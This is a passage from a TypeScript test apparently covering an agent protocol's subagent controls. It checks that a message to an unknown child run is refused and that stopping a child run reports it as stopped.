    const sendId = h.request(KERYX_ACP_EXTENSION_METHODS.childSend, { sessionId, runId: "no-such-run", text: "hi" });
    expect((await h.waitFor((f) => f.id === sendId)).result).toMatchObject({ refused: "unknown-child" });

    const stopId = h.request(KERYX_ACP_EXTENSION_METHODS.childStop, { sessionId, runId });
    expect((await h.waitFor((f) => f.id === stopId)).result).toEqual({ state: "stopped" });
    const stopped = await h.waitFor((f) => {
      const e = (f as Fleet).params?.event;
      return f.method === KERYX_ACP_EXTENSION_METHODS.subagent && e?.["status"] === "done" && e["detail"] === "stopped";
    });
    expect(stopped).toBeDefined();
    await h.end();
  }, T);
});
